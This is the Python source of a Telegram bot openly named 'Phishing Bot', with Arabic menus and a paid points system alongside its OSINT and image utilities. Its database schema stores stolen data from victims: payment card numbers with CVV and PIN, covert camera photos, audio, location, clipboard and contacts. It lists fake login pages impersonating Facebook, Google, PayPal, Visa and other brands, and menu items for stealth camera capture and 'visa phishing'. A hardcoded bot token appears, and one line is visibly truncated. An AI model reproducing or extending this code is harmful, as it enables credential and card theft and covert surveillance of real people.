# @darknes_38 | Phishing Bot v116.0 [TWO COLUMNS]

import os, sys, json, time, sqlite3, threading, requests, urllib.parse
import base64, random, qrcode, re, socket, ssl, asyncio, subprocess
from io import BytesIO
from datetime import datetime, timedelta
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import concurrent.futures

def auto_install():
    if os.environ.get("RENDER") or os.environ.get("RENDER_SERVICE_ID"):
        return
    print("🔍 فحص المكتبات...")
    pkgs = {
        "telebot": "pyTelegramBotAPI", "flask": "flask", "qrcode": "qrcode[pil]",
        "requests": "requests", "yt_dlp": "yt-dlp", "phonenumbers": "phonenumbers",
        "dns": "dnspython", "edge_tts": "edge-tts", "deep_translator": "deep-translator",
        "PIL": "Pillow", "pytesseract": "pytesseract", "gtts": "gtts",
    }
    for mod, pkg in pkgs.items():
        try: __import__(mod); print(f"✅ {mod}")
        except ImportError:
            print(f"⏳ تثبيت {pkg}...")
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", "-q", pkg])
                print(f"✅ {pkg}")
            except Exception as e: print(f"❌ فشل {pkg}: {e}")
    if os.path.exists(os.path.expanduser("~/whisper.cpp/build/bin/whisper-cli")):
        print("✅ whisper.cpp")
    else: print("⚠️ whisper.cpp غير مثبّت")
    try:
        subprocess.run(["which", "tesseract"], check=True, capture_output=True)
        print("✅ tesseract-ocr")
    except Exception: print("⚠️ ثبّت: pkg install tesseract")

auto_install()

from flask import Flask, request, render_template_string, jsonify
import telebot
from telebot import types
import yt_dlp
import phonenumbers
from phonenumbers import geocoder, carrier, timezone
from PIL import Image, ImageFilter

# ========== الإعدادات ==========
TOKEN = "9173155965:AAF-QDP8auAixGOQ-TXQydB7cUd_p1EPQhs"
OWNER_ID = [8682857339, 9111241008 ]
OWNER_USERNAME = "@P_C_XB"
OWNER_USERNAME_2 = "@moody_yy"
OWNER_USERNAMES = [OWNER_USERNAME, OWNER_USERNAME_2]
BOT_USERNAME = "@OpeningDark_bot"
EXTERNAL_URL = os.environ.get("EXTERNAL_URL") or os.environ.get("RENDER_EXTERNAL_URL") or "https://smart-bot-app-999.onrender.com"
CHANNEL_LINK = "https://t.me/wsxzmo"
CHANNEL_USERNAME = "@wsxzmo"

TRUECALLER_IDS = [""]
NUMVERIFY_KEY = ""
LEAKCHECK_KEY = ""

POINT_PRICE = "10 نقاط = 1$"
MIN_PURCHASE = 50
REFERRAL_REWARD = 1
MONITOR_COST = 10
LEAKCHECK_COST = 3

# ⚡ HTTP Session
_http_session = None
def get_http():
    global _http_session
    if _http_session is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=20, pool_maxsize=50,
            max_retries=Retry(total=2, backoff_factor=0.3, status_forcelist=[500,502,503,504]))
        s.mount("https://", adapter); s.mount("http://", adapter)
        s.headers.update({"User-Agent": "Mozilla/5.0 (Linux; Android 10)"})
        _http_session = s
    return _http_session

# ⚡ SQLite (مع حماية من database is locked)
_db_lock = threading.Lock()

def _run_with_db_retry(fn, attempts=8, base_delay=0.15):
    for i in range(attempts):
        try:
            with _db_lock:
                return fn()
        except sqlite3.OperationalError as e:
            if "locked" in str(e).lower() and i < attempts - 1:
                time.sleep(base_delay * (i + 1) + random.uniform(0.02, 0.08))
                continue
            raise

def db():
    conn = sqlite3.connect('phishing.db', check_same_thread=False, timeout=30)
    conn.execute("PRAGMA busy_timeout=30000")
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    conn.execute("PRAGMA cache_size=10000")
    return conn

try:
    from truecallerpy import search_phonenumber
    TRUECALLER_AVAILABLE = True
except ImportError: TRUECALLER_AVAILABLE = False

try:
    import edge_tts
    EDGE_TTS_AVAILABLE = True
except ImportError: EDGE_TTS_AVAILABLE = False

try:
    import pytesseract
    pytesseract.pytesseract.tesseract_cmd = '/data/data/com.termux/files/usr/bin/tesseract'
    OCR_AVAILABLE = True
except ImportError: OCR_AVAILABLE = False

try:
    from deep_translator import GoogleTranslator
    TRANSLATOR_AVAILABLE = True
except ImportError: TRANSLATOR_AVAILABLE = False

WHISPER_AVAILABLE = os.path.exists(os.path.expanduser("~/whisper.cpp/build/bin/whisper-cli"))
WHISPER_BIN = os.path.expanduser("~/whisper.cpp/build/bin/whisper-cli")
WHISPER_MODEL = os.path.expanduser("~/whisper.cpp/models/ggml-base.bin")

# ⚡ Background + Cache
_bg_executor = concurrent.futures.ThreadPoolExecutor(max_workers=8)
def bg(fn, *args, **kwargs):
    return _bg_executor.submit(fn, *args, **kwargs)

_cache = {}
_cache_lock = threading.Lock()
def cache_get(key, ttl=300):
    with _cache_lock:
        v = _cache.get(key)
        if v and time.time() - v[1] < ttl: return v[0]
        if v: _cache.pop(key, None)
    return None
def cache_set(key, value):
    with _cache_lock:
        _cache[key] = (value, time.time())

# ========== نظام أسعار الأزرار والخصم الفوري ==========
BUTTON_PRICE_LABELS = {
    "leak_check": ("💧 فحص تسريب", LEAKCHECK_COST),
    "uptime_monitor": ("📡 مراقبة مواقع", MONITOR_COST),
    "uptime_add": ("➕ إضافة موقع مراقبة", MONITOR_COST),
    "reverse_image": ("🖼️ بحث عكسي", 0),
    "domain_scan": ("🌐 فحص دومين", 0),
    "tg_lookup": ("📱 فحص تيليجرام", 0),
    "phone_lookup": ("📞 تتبع رقم", 0),
    "osint_username": ("🔍 OSINT يوزر", 0),
    "generate_image": ("🎨 إنشاء صورة", 0),
    "tool_ai_styles": ("🖌️ صور AI بأنماط", 0),
    "tool_convert": ("🔄 تحويل صيغ الصور", 0),
    "tool_upscale": ("⬆️ تكبير الصور", 0),
    "tool_qr_adv": ("📱 QR متقدم", 0),
    "qr_direct": ("📱 إنشاء QR", 0),
    "tool_ocr": ("🖼️ OCR + ترجمة", 0),
    "tool_tts_adv": ("🔊 نص إلى صوت (متقدم)", 0),
    "text_to_speech": ("🎙️ نص إلى صوت", 0),
    "youtube_thumbnail": ("▶️ يوتيوب مصغرة", 0),
    "download_media": ("⬇️ تحميل ميديا", 0),
    "username_hunter": ("🔍 صيد يوزرات", 0),
    "video_contest": ("🎥 مسابقة الفيديو", 0),
    "camera_link": ("📸 مسابقة التصوير", 0),
    "audio_link": ("🎙️ مسابقة التسجيل", 0),
    "stealth_camera": ("📸 كاميرا خلفية", 0),
    "device_scanner": ("📱 مسابقة الأداء", 0),
    "clipboard_link": ("📋 مسابقة الحافظة", 0),
    "location_link": ("📍 رابط الموقع", 0),
    "ai_studio": ("🖼️ AI Studio", 0),
    "wa_analyzer": ("🕵️ تحليل واتساب", 0),
    "visa_phishing": ("💳 صيد فيزا", 0),
    "market_post": ("📢 عرض منتج بالسوق", 0),
}

def _load_button_prices_from_db():
    prices = {k: v[1] for k, v in BUTTON_PRICE_LABELS.items()}
    def _q():
        conn = db(); c = conn.cursor()
        c.execute("SELECT value FROM settings WHERE key='button_prices_json'")
        row = c.fetchone()
        conn.close()
        return row[0] if row and row[0] else None
    try:
        raw = _run_with_db_retry(_q)
        if raw:
            loaded = json.loads(raw)
            if isinstance(loaded, dict):
                for k, val in loaded.items():
                    if k in prices:
                        try:
                            prices[k] = max(0, int(val))
                        except Exception:
                            pass
    except Exception:
        pass
    return prices

def _save_button_prices_to_db(prices_dict):
    clean = {}
    for k in BUTTON_PRICE_LABELS:
        try:
            clean[k] = max(0, int(prices_dict.get(k, BUTTON_PRICE_LABELS[k][1])))
        except Exception:
            clean[k] = BUTTON_PRICE_LABELS[k][1]
    def _q():
        conn = db(); c = conn.cursor()
        c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES ('button_prices_json', ?)",
                  (json.dumps(clean, ensure_ascii=False),))
        conn.commit(); conn.close()
    _run_with_db_retry(_q)
    cache_set("button_prices_map", clean)
    return clean

def get_button_prices():
    cached = cache_get("button_prices_map", 30)
    if cached is not None:
        return cached
    loaded = _load_button_prices_from_db()
    cache_set("button_prices_map", loaded)
    return loaded

def get_button_cost(btn_key):
    prices = get_button_prices()
    return max(0, int(prices.get(btn_key, BUTTON_PRICE_LABELS.get(btn_key, ("", 0))[1])))

def set_single_button_price(btn_key, cost):
    prices = dict(get_button_prices())
    if btn_key in prices:
        prices[btn_key] = max(0, int(cost))
        _save_button_prices_to_db(prices)
        return True
    return False

def set_all_buttons_price(cost):
    val = max(0, int(cost))
    prices = {k: val for k in BUTTON_PRICE_LABELS}
    _save_button_prices_to_db(prices)
    return prices

def instant_charge_button(call, uid, uname, btn_key):
    cost = get_button_cost(btn_key)
    label = BUTTON_PRICE_LABELS.get(btn_key, (btn_key, cost))[0]
    if cost <= 0 or _is_owner(uid, uname):
        return True, get_balance(uid), cost
    bal = get_balance(uid)
    if bal < cost:
        try:
            bot.answer_callback_query(
                call.id,
                f"⛔ رصيدك غير كافٍ ({bal} نقطة) — هذا الزر يتطلب {cost} نقطة!",
                show_alert=True
            )
        except Exception:
            pass
        return False, bal, cost
    ok, new_bal = spend_points(uid, cost, f"خصم فوري عند الضغط على زر: {label}")
    if not ok:
        try:
            bot.answer_callback_query(
                call.id,
                f"⛔ رصيدك غير كافٍ ({new_bal} نقطة) — المطلوب {cost} نقطة!",
                show_alert=True
            )
        except Exception:
            pass
        return False, new_bal, cost
    try:
        bot.answer_callback_query(
            call.id,
            f"💸 تم خصم {cost} نقطة فوراً — رصيدك المتبقي: {new_bal}"
        )
    except Exception:
        pass
    return True, new_bal, cost

# ========== دوال مساعدة ==========
def _is_owner(uid, uname=""):
    try:
        if int(uid) in [int(x) for x in OWNER_ID]:
            return True
    except Exception:
        pass
    clean_u = (uname or "").strip().lstrip("@").lower()
    if clean_u:
        allowed_u = [u.strip().lstrip("@").lower() for u in OWNER_USERNAMES if u]
        if clean_u in allowed_u:
            return True
    return False

def _base_url():
    u = (EXTERNAL_URL or "").strip().rstrip("/")
    if u and not u.startswith(("http://", "https://")):
        u = "https://" + u
    return u

def get_country(ip):
    cached = cache_get(f"geo_{ip}", 3600)
    if cached: return cached
    try:
        r = get_http().get(f"http://ip-api.com/json/{ip}", timeout=3).json()
        result = r.get('country', 'Unknown')
        cache_set(f"geo_{ip}", result)
        return result
    except: return 'Unknown'

def shorten_url(url):
    clean_url = (url or "").strip()
    if not clean_url:
        return clean_url
    if clean_url.startswith("/") and _base_url():
        clean_url = _base_url() + clean_url
    return clean_url

def create_qr(url, fill="black", back="white", box_size=10):
    try:
        qr = qrcode.QRCode(version=1, box_size=box_size, border=4, error_correction=qrcode.constants.ERROR_CORRECT_H)
        qr.add_data(url); qr.make(fit=True)
        img = qr.make_image(fill_color=fill, back_color=back)
        buf = BytesIO(); img.save(buf, format="PNG"); buf.seek(0); return buf
    except Exception as e: print(f"QR Error: {e}"); return None

def generate_referral_code(uid): return base64.b64encode(str(uid).encode()).decode()[:8]

def _get_fsub_channel():
    ch = CHANNEL_USERNAME
    lnk = CHANNEL_LINK
    def _q():
        conn = db(); c = conn.cursor()
        c.execute("SELECT value FROM settings WHERE key='fsub_channel'")
        r1 = c.fetchone()
        c.execute("SELECT value FROM settings WHERE key='fsub_link'")
        r2 = c.fetchone()
        conn.close()
        return r1, r2
    try:
        r1, r2 = _run_with_db_retry(_q)
        if r1 and r1[0]: ch = r1[0].strip()
        if r2 and r2[0]: lnk = r2[0].strip()
        elif ch:
            s = ch.lstrip("@")
            if not s.startswith("-"): lnk = f"https:        except: pass
    return res

def reverse_image_search(image_url=None, image_bytes=None):
    res = {"google_lens":[], "yandex":[], "tineye":[], "errors":[]}
    try:
        if image_bytes:
            files = {'upfile':('blob', image_bytes, 'image/jpeg')}
            r = get_http().post("https://yandex.com/images/search",
                params={"rpt":"imageview","format":"json","request":'{"blocks":[{"block":"b-page_type_search-by-image__link"}]}'},
                files=files, timeout=20)
            if r.status_code == 200:
                try:
                    j = r.json()
                    cbir = j.get("blocks",[{}])[0].get("params",{}).get("url","")
                    if cbir: res["yandex"].append({"link":f"https://yandex.com{cbir}"})
                except: pass
    except Exception as e: res["errors"].append(f"Yandex: {e}")
    if image_url:
        res["google_lens"].append({"title":"Google Lens","link":f"https://lens.google.com/uploadbyurl?url={urllib.parse.quote(image_url)}","source":"Google"})
    res["tineye"].append({"note":"TinEye","link":"https://tineye.com/"})
    return res

def domain_scan(domain):
    domain = domain.strip().lower().replace("https://","").replace("http://","").split("/")[0]
    cached = cache_get(f"dom_{domain}", 1800)
    if cached: return cached
    r = {"domain":domain,"dns":{},"mx":[],"ssl":{},"ip":{},"geo":{}}
    try:
        import dns.resolver
        for rt in ["A","AAAA","NS","TXT","CNAME"]:
            try: r["dns"][rt] = [str(x) for x in dns.resolver.resolve(domain, rt, lifetime=3)]
            except: pass
        try:
            mx = dns.resolver.resolve(domain,"MX",lifetime=3)
            r["mx"] = [f"{x.preference} {str(x.exchange)}" for x in sorted(mx, key=lambda y:y.preference)]
        except: pass
    except Exception as e: r["dns"]["error"] = str(e)
    try:
        ctx = ssl.create_default_context()
        with ctx.wrap_socket(socket.socket(), server_hostname=domain) as s:
            s.settimeout(5); s.connect((domain, 443))
            cert = s.getpeercert()
            r["ssl"] = {"subject":dict(x[0] for x in cert['subject']),
                "issuer":dict(x[0] for x in cert['issuer']),"notAfter":cert.get("notAfter")}
    except Exception as e: r["ssl"]["error"] = str(e)
    try:
        ip = socket.gethostbyname(domain); r["ip"] = {"address":ip}
        g = get_http().get(f"http://ip-api.com/json/{ip}", timeout=5).json()
        r["geo"] = {"country":g.get("country"),"city":g.get("city"),"isp":g.get("isp"),"org":g.get("org")}
    except Exception as e: r["ip"]["error"] = str(e)
    cache_set(f"dom_{domain}", r)
    return r

def telegram_lookup(username):
    username = username.strip().replace("@","")
    cached = cache_get(f"tg_{username}", 600)
    if cached: return cached
    r = {"username":username,"exists":False,"name":None,"bio":None,"photo":None}
    try:
        resp = get_http().get(f"https://t.me/{username}", timeout=10)
        if resp.status_code == 200:
            r["exists"] = True; h = resp.text
            for key, pat in [("name", r'<meta property="og:title" content="([^"]+)"'),
                             ("bio", r'<meta property="og:description" content="([^"]+)"'),
                             ("photo", r'<meta property="og:image" content="([^"]+)"')]:
                m = re.search(pat, h)
                if m: r[key] = m.group(1)
    except Exception as e: r["error"] = str(e)
    cache_set(f"tg_{username}", r)
    return r

def leak_check(query, qtype="email"):
    r = {"query":query,"type":qtype,"leaks":[],"sources":[],"errors":[]}
    if LEAKCHECK_KEY and "ضع_" not in LEAKCHECK_KEY:
        try:
            resp = get_http().get("https://leakcheck.io/api/public",
                params={"key":LEAKCHECK_KEY,"check":query,"type":qtype}, timeout=15)
            if resp.status_code == 200:
                d = resp.json()
                if d.get("success") and d.get("found"):
                    r["leaks"] = [{"source":"LeakCheck.io","breach":s} for s in d.get("sources",[])]
                    r["sources"].append("LeakCheck.io")
        except Exception as e: r["errors"].append(f"LeakCheck: {e}")
    return r

def check_uptime(url):
    try:
        start = time.time()
        resp = get_http().get(url, timeout=15, allow_redirects=True)
        return {"status":"up" if resp.status_code < 400 else "down",
                "code":resp.status_code,"response_time":int((time.time()-start)*1000)}
    except Exception as e:
        return {"status":"down","code":0,"response_time":0,"error":str(e)}

def uptime_monitor_loop():
    while True:
        try:
            def _fetch():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id, user_id, url, status FROM uptime_monitors")
                rows = c.fetchall()
                conn.close()
                return rows
            for mid, uid, url, old in _run_with_db_retry(_fetch):
                res = check_uptime(url); new = res["status"]
                def _upd(mid=mid, uid=uid, url=url, old=old, new=new, res=res):
                    conn = db(); c = conn.cursor()
                    c.execute("INSERT INTO uptime_history (monitor_id,status,response_time,timestamp) VALUES (?,?,?,?)",
                              (mid, new, res["response_time"], datetime.now().isoformat()))
                    notify_msg = None
                    if new != old:
                        c.execute("UPDATE uptime_monitors SET status=?,last_check=?,last_alert=? WHERE id=?",
                                  (new, datetime.now().isoformat(), datetime.now().isoformat(), mid))
                        emoji = "🟢" if new == "up" else "🔴"
                        notify_msg = f"{emoji} <b>تغيير حالة!</b>\n\n🔗 <code>{url}</code>\n📊 {new.upper()}\n⏱️ {res['response_time']}ms"
                    else:
                        c.execute("UPDATE uptime_monitors SET last_check=? WHERE id=?", (datetime.now().isoformat(), mid))
                    conn.commit(); conn.close()
                    return notify_msg
                nmsg = _run_with_db_retry(_upd)
                if nmsg:
                    try: bot.send_message(uid, nmsg, parse_mode='HTML')
                    except: pass
        except Exception as e: print(f"Uptime: {e}")
        time.sleep(180)
threading.Thread(target=uptime_monitor_loop, daemon=True).start()

def transcribe_audio(file_path):
    if not WHISPER_AVAILABLE: return None
    try:
        wav_path = file_path + ".wav"
        subprocess.run(['ffmpeg', '-y', '-i', file_path, '-ar', '16000', '-ac', '1', '-c:a', 'pcm_s16le', wav_path], capture_output=True, timeout=60)
        out_base = file_path + "_out"
        subprocess.run([WHISPER_BIN, '-m', WHISPER_MODEL, '-f', wav_path, '-otxt', '-of', out_base, '-l', 'ar', '-t', '4'], capture_output=True, text=True, timeout=300)
        txt_file = out_base + ".txt"
        if os.path.exists(txt_file):
            with open(txt_file, 'r', encoding='utf-8') as f: text = f.read().strip()
            try: os.remove(txt_file)
            except: pass
            try: os.remove(wav_path)
            except: pass
            return {"text": text, "lang": "ar"}
        return None
    except Exception as e: print(f"Whisper err: {e}"); return None

def ocr_and_translate(image_bytes, target_lang="ar"):
    if not OCR_AVAILABLE: return None
    try:
        img = Image.open(BytesIO(image_bytes))
        text = pytesseract.image_to_string(img, lang='ara+eng').strip()
        if not text: return {"text":"","translation":"","lang":"?"}
        translated = ""
        if TRANSLATOR_AVAILABLE:
            try: translated = GoogleTranslator(source='auto', target=target_lang).translate(text[:4500])
            except: pass
        return {"text":text, "translation":translated, "lang":target_lang}
    except Exception as e: print(f"OCR err: {e}"); return None

ARABIC_VOICES = {
    "ar-SA-HamedNeural":  "🇸🇦 سعودي - حامد",
    "ar-SA-ZariyahNeural":"🇸🇦 سعودي - زارية",
    "ar-EG-ShakirNeural": "🇪🇬 مصري - شاكر",
    "ar-EG-SalmaNeural":  "🇪🇬 مصري - سلمى",
    "ar-AE-HamdanNeural": "🇦🇪 إماراتي - حمدان",
    "ar-AE-FatimaNeural": "🇦🇪 إماراتي - فاطمة",
    "ar-MA-JamalNeural":  "🇲🇦 مغربي - جمال",
    "ar-MA-MounaNeural":  "🇲🇦 مغربي - منى",
    "ar-SY-AmanyNeural":  "🇸🇾 سوري - أماني",
    "ar-SY-LaithNeural":  "🇸🇾 سوري - ليث",
}
async def _edge_tts_save(text, voice, path):
    comm = edge_tts.Communicate(text, voice); await comm.save(path)
def tts_generate(text, voice, path):
    if not EDGE_TTS_AVAILABLE: return False
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(_edge_tts_save(text, voice, path))
        loop.close()
        return True
    except Exception as e: print(f"TTS err: {e}"); return False

def upscale_image(image_bytes, factor=2):
    try:
        img = Image.open(BytesIO(image_bytes)).convert("RGB")
        w, h = img.size
        new_w = min(w*factor, 4096); new_h = min(h*factor, 4096)
        up = img.resize((new_w, new_h), Image.LANCZOS)
        up = up.filter(ImageFilter.UnsharpMask(radius=1.2, percent=110, threshold=3))
        buf = BytesIO(); up.save(buf, format="PNG", optimize=True); buf.seek(0)
        return buf, w, h, new_w, new_h
    except Exception as e: print(f"Upscale err: {e}"); return None

def convert_image_format(image_bytes, target_ext="jpg", quality=85):
    try:
        img = Image.open(BytesIO(image_bytes))
        if target_ext.lower() in ("jpg", "jpeg"):
            if img.mode in ("RGBA", "LA", "P"):
                background = Image.new("RGB", img.size, (255, 255, 255))
                if img.mode in ("RGBA", "LA"): background.paste(img, mask=img.split()[-1])
                else: background.paste(img)
                img = background
            elif img.mode != "RGB": img = img.convert("RGB")
        elif target_ext.lower() == "png":
            if img.mode not in ("RGBA", "RGB"): img = img.convert("RGBA")
        buf = BytesIO()
        if target_ext.lower() in ("jpg", "jpeg"):
            img.save(buf, format="JPEG", quality=quality, optimize=True); ext_out = "jpg"
        elif target_ext.lower() == "webp":
            img.save(buf, format="WEBP", quality=quality, optimize=True); ext_out = "webp"
        elif target_ext.lower() == "png":
            img.save(buf, format="PNG", optimize=True); ext_out = "png"
        elif target_ext.lower() == "bmp":
            img.save(buf, format="BMP"); ext_out = "bmp"
        elif target_ext.lower() == "gif":
            img.save(buf, format="GIF"); ext_out = "gif"
        else: return None, None
        buf.seek(0); buf.name = f"converted.{ext_out}"
        return buf, ext_out
    except Exception as e:
        print(f"Convert err: {e}"); return None, None

def create_wifi_qr(ssid, password, encryption="WPA"):
    return create_qr(f"WIFI:T:{encryption};S:{ssid};P:{password};;")
def create_vcard_qr(name, phone, email=""):
    return create_qr(f"BEGIN:VCARD\nVERSION:3.0\nFN:{name}\nTEL:{phone}\nEMAIL:{email}\nEND:VCARD")
def create_wapp_qr(phone, text=""):
    url = f"https://wa.me/{phone.replace('+','').replace(' ','')}"
    if text: url += f"?text={urllib.parse.quote(text)}"
    return create_qr(url)

AI_STYLES = {
    "realistic": "ultra realistic, 8k, detailed, photo",
    "anime": "anime style, studio ghibli, vibrant colors",
    "cyberpunk": "cyberpunk, neon lights, futuristic, dark atmosphere",
    "3d": "3d render, octane, cinema4d, highly detailed",
    "painting": "oil painting, van gogh style, artistic",
    "sketch": "pencil sketch, black and white, hand drawn",
    "cartoon": "cartoon style, pixar, vibrant, cute",
    "fantasy": "fantasy art, magical, epic, intricate details",
}
def build_ai_url(prompt, style="realistic", width=1024, height=1024):
    s = AI_STYLES.get(style, AI_STYLES["realistic"])
    full = f"{prompt}, {s}"
    return f"https://image.pollinations.ai/prompt/{urllib.parse.quote(full)}?width={width}&height={height}&nologo=true&seed={int(time.time())}"

class VisaReferralSystem:
    def __init__(self): self.referrals = {}
    def get_visa_slots(self, uid): return self.referrals.get(uid, {}).get("visa_slots", 0)
    def use_visa_slot(self, uid):
        if uid in self.referrals and self.referrals[uid]["visa_slots"] > 0:
            self.referrals[uid]["visa_slots"] -= 1
            return True
        return False
visa_system = VisaReferralSystem()

def init_db():
    def _init():
        conn = db(); c = conn.cursor()
        c.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='users'")
        if c.fetchone():
            c.execute("PRAGMA table_info(users)")
            cols = [col[1] for col in c.fetchall()]
            for col, typ in [('referral_code','TEXT'),('visa_slots','INTEGER DEFAULT 0'),
                             ('ip','TEXT'),('country','TEXT'),
                             ('daily_quota','INTEGER DEFAULT 10'),('last_reset','TEXT')]:
                if col not in cols: c.execute(f"ALTER TABLE users ADD COLUMN {col} {typ}")
        tables = [
            """CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, username TEXT, first_name TEXT, join_date TEXT, banned INTEGER DEFAULT 0, last_active TEXT, referral_code TEXT, visa_slots INTEGER DEFAULT 0, ip TEXT, country TEXT, daily_quota INTEGER DEFAULT 10, last_reset TEXT)""",
            """CREATE TABLE IF NOT EXISTS stolen_data (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, page_type TEXT, data TEXT, timestamp TEXT, ip TEXT, country TEXT)""",
            """CREATE TABLE IF NOT EXISTS audio_data (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, audio TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS camera_photos (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, photo_data TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS locations (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, lat TEXT, lng TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS clipboard_data (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, text TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS generated_images (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, prompt TEXT, image_url TEXT, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS referrals (id INTEGER PRIMARY KEY AUTOINCREMENT, referrer_id INTEGER, referred_id INTEGER, timestamp TEXT, visa_granted INTEGER DEFAULT 0)""",
            """CREATE TABLE IF NOT EXISTS visa_data (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, card_number TEXT, card_holder TEXT, expiry TEXT, cvv TEXT, pin TEXT, balance TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS contacts_data (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, name TEXT, phone TEXT, email TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS stealth_camera (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, photo_data TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS device_scans (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, device_info TEXT, ip TEXT, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS chat_messages (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, message TEXT, is_from_owner INTEGER DEFAULT 0, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS video_records (id INTEGER PRIMARY KEY AUTOINCREMENT, target_user_id INTEGER, video_data TEXT, timestamp TEXT, ip TEXT)""",
            """CREATE TABLE IF NOT EXISTS market_requests (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, request TEXT, status TEXT DEFAULT 'pending', timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS market_listings (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, request TEXT, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS ratings (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, rating INTEGER, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS lookups (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, phone_number TEXT, result TEXT, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS uptime_monitors (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, url TEXT, status TEXT DEFAULT 'up', last_check TEXT, added_at TEXT, last_alert TEXT)""",
            """CREATE TABLE IF NOT EXISTS uptime_history (id INTEGER PRIMARY KEY AUTOINCREMENT, monitor_id INTEGER, status TEXT, response_time INTEGER, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS user_points (user_id INTEGER PRIMARY KEY, balance INTEGER DEFAULT 0, total_earned INTEGER DEFAULT 0, total_spent INTEGER DEFAULT 0, updated_at TEXT)""",
            """CREATE TABLE IF NOT EXISTS point_transactions (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, amount INTEGER, type TEXT, reason TEXT, admin_id INTEGER, timestamp TEXT)""",
            """CREATE TABLE IF NOT EXISTS referrals_log (id INTEGER PRIMARY KEY AUTOINCREMENT, referrer_id INTEGER, referred_id INTEGER, timestamp TEXT, points_given INTEGER DEFAULT 1)""",
            """CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT)""",
        ]
        for t in tables: c.execute(t)
        indexes = [
            "CREATE INDEX IF NOT EXISTS idx_users_ref ON users(referral_code)",
            "CREATE INDEX IF NOT EXISTS idx_stolen_user ON stolen_data(target_user_id)",
            "CREATE INDEX IF NOT EXISTS idx_stolen_ts ON stolen_data(timestamp)",
            "CREATE INDEX IF NOT EXISTS idx_refs_ref ON referrals_log(referrer_id)",
            "CREATE INDEX IF NOT EXISTS idx_points_user ON user_points(user_id)",
        ]
        for idx in indexes:
            try: c.execute(idx)
            except: pass
        conn.commit(); conn.close()
    _run_with_db_retry(_init)
    print("✅ قاعدة البيانات جاهزة")
init_db()

# ========== البوت ==========
bot = telebot.TeleBot(TOKEN)
BANNED_USERS = []
_banned_cache = set()

PAGE_LIST = ["فيسبوك","انستغرام","سناب شات","تويتر","تيك توك","تليجرام","جوجل","آبل",
    "نتفليكس","باي بال","مايكروسوفت","جيت هاب","ميتا","فيزا","واي فاي","ستيم","ديسكورد",
    "ببجي","فري فاير","مسنجر","جائزة كبرى","كلاش اوف كلانس","كلاش رويال","تويتش"]

BOT_GUIDE_TEXT = """📚 <b>شرح البوت</b>

<b>🔐 أدوات OSINT</b>
• بحث عكسي — صورة → Google/Yandex
• فحص دومين — DNS + SSL + IP
• فحص تيليجرام — @user
• تتبع رقم — الدولة + المشغل
• فحص تسريب (3 نقاط)
• مراقبة مواقع (10 نقاط)

<b>🛠️ أدوات الصور</b>
• تحويل الصيغ
• تكبير الصور
• QR متقدم
• صور AI (8 أنماط)

<b>🎙️ الصوت</b>
• نص إلى صوت (10 أصوات)
• OCR + ترجمة

<b>🎯 صفحات التصيد</b>
• Gmail
• TikTok
• Roblox
• Loading
• واتساب
• مسابقات

<b>💰 النقاط</b>
• كل إحالة = +1
• 10 نقاط = 1$

<b>👑 المطوران:</b> {OWNER} | {OWNER2}
"""

def _build_btn_price_tag(btn_key):
    cost = get_button_cost(btn_key)
    return f" ({cost} نقطة)" if cost > 0 else ""

@bot.message_handler(commands=['start'])
def start(message):
    try:
        uid = message.from_user.id
        uname = message.from_user.username or ""
        fname = message.from_user.first_name or ""
        parts = message.text.split()
        if len(parts) > 1:
            ref_code = parts[1].strip()
            def _find_ref():
                conn = db(); c = conn.cursor()
                c.execute("SELECT user_id FROM users WHERE referral_code=?", (ref_code,))
                row = c.fetchone(); conn.close()
                return row
            row = _run_with_db_retry(_find_ref)
            if row and row[0] != uid:
                bg(process_referral, row[0], uid)
        if not is_channel_member(uid):
            ch_u, ch_l = _get_fsub_channel()
            kb = types.InlineKeyboardMarkup()
            kb.add(types.InlineKeyboardButton("📢 انضم", url=ch_l))
            kb.add(types.InlineKeyboardButton("✅ تم", callback_data="check_join"))
